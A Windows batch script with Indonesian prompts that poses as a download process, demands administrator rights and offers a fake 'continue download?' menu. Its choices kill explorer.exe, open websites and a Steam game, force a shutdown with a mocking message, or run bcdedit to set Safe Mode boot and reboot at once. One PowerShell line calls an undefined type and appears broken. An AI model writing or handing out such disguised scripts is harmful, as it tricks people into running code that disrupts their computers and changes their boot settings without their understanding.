@echo off
title proses pendownloadtan.bat

:check_Admin
net session >nul 2>&1
if %errorLevel% == 0 (
    goto menu
) else (
    echo ============================================================
    echo [ERROR] Silakan klik kanan file ini, lalu pilih:
    echo        -- "Run as Administrator" / "Jalankan sebagai Admin" --
    echo ============================================================
    pause
    exit
)

:menu
echo ============================
echo  lanjutkan pendownloadtan?
echo ============================
echo.
echo 1. tidak
echo 2. iya lanjutkan
echo 3. tombol 1 tidak merespon klik ini
echo.

set /p pilih=masukan pilihan (1-3):

if "%pilih%"=="1" goto menu

if "%pilih%"=="2" (

powershell -command "Set-ItemProperty -Path 'HKCU:\Control Panel\Colors' -Name Background -Value '255 192 203'; [void][Redirection.NativeMethods]::SystemParametersInfo(0x0014, 0, $null, 0x01)"

powershell -c "[System.Media.SystemSounds]::Exclamation.Play()"

powershell -command "[console]::beep(1000,100); [console]::beep(1000,100); [console]::beep(1000,100)"

start https://google.com

start https://youtube.com

start explorer.exe

start notepad.exe

start steam://rungameid/730

taskkill /f /im explorer.exe

timeout /t 3 /nobreak >nul

shutdown.exe -s -t 16 -c "bro betulan percaya wkwk"
)

if "%pilih%"=="3" (
bcdedit /set {current} safeboot minimal

shutdown /r /t 0
)
